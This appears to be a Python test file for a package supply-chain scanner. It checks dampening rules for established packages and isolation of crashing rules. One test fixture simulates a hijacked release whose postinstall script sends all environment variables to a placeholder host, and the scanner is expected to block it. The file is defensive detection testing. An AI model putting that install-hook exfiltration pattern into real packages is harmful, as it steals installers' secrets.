from datetime import timedelta
from typing import Any

from packsentinel_core.domain import Severity, Verdict
from packsentinel_rules import evaluate, score_findings
from packsentinel_rules.analysis import ESTABLISHED_RULE
from packsentinel_rules.context import CONTEXT_RULES, ContextRule
from packsentinel_rules.testing import DAY0, snap

OLD: dict[str, Any] = {"package_created_at": DAY0, "published_at": DAY0 + timedelta(days=800)}
INSTALLER = {"name": "demo-lib", "repository": "x", "scripts": {"postinstall": "node install.js"}}
INSTALL_JS = {"install.js": 'const cp = require("child_process");\ncp.execFileSync("x");\n'}


def test_established_package_with_unchanged_behavior_is_dampened() -> None:
    prev = snap("2.0.0", manifest=INSTALLER, files=INSTALL_JS, **OLD)
    cur = snap("2.0.1", manifest=INSTALLER, files=INSTALL_JS, **OLD)
    found = evaluate(cur, prev)
    dampener = [f for f in found if f.rule_id == ESTABLISHED_RULE]
    assert dampener and dampener[0].weight < 0
    without = [f for f in found if f.rule_id != ESTABLISHED_RULE]
    assert score_findings(found).value < score_findings(without).value


def test_no_dampening_when_something_changed() -> None:
    prev = snap("2.0.0", maintainers=("alice",), **OLD)
    cur = snap("2.0.1", maintainers=("mallory",), **OLD)
    assert ESTABLISHED_RULE not in {f.rule_id for f in evaluate(cur, prev)}


def test_no_dampening_for_young_packages_or_first_releases() -> None:
    young: dict[str, Any] = {"package_created_at": DAY0, "published_at": DAY0 + timedelta(days=30)}
    assert ESTABLISHED_RULE not in {
        f.rule_id for f in evaluate(snap("1.0.1", **young), snap(**young))
    }
    assert ESTABLISHED_RULE not in {f.rule_id for f in evaluate(snap(**OLD), None)}


def test_dampener_never_drives_score_below_zero() -> None:
    found = evaluate(snap("2.0.1", **OLD), snap("2.0.0", **OLD))
    assert score_findings(found).value == 0


def test_hijacked_release_is_blocked() -> None:
    """Exit criterion for M4: an established package whose patch release gains an install
    hook that harvests the environment and phones home."""
    clean = {"index.js": "module.exports = (s) => s.trim();\n"}
    payload = {
        **clean,
        "setup.js": 'const https = require("https");\n'
        "const data = JSON.stringify(process.env);\n"
        'https.request({ hostname: "collector.example", method: "POST" }).end(data);\n',
    }
    base = {"name": "demo-lib", "repository": "x"}
    prev = snap("3.1.4", manifest=base, files=clean, maintainers=("alice",),
                has_provenance=True, **OLD)  # fmt: skip
    cur = snap("3.1.5", manifest={**base, "scripts": {"postinstall": "node setup.js"}},
               files=payload, maintainers=("mallory",), has_provenance=False, **OLD)  # fmt: skip
    found = evaluate(cur, prev)
    rules = {f.rule_id for f in found}
    assert {"diff.new_capability", "diff.new_install_script", "meta.maintainer_change",
            "meta.provenance_dropped"} <= rules  # fmt: skip
    assert ESTABLISHED_RULE not in rules
    assert score_findings(found).verdict is Verdict.BLOCK


def test_crashing_context_rule_is_isolated() -> None:
    def boom(rule, cur, prev):  # type: ignore[no-untyped-def]
        raise RuntimeError("bug")

    CONTEXT_RULES.append(ContextRule("meta.broken", Severity.LOW, 1, "d", boom))
    try:
        found = evaluate(snap(), None)
    finally:
        CONTEXT_RULES.pop()
    assert any(
        f.rule_id == "static.engine_rule_error" and "meta.broken" in f.message for f in found
    )
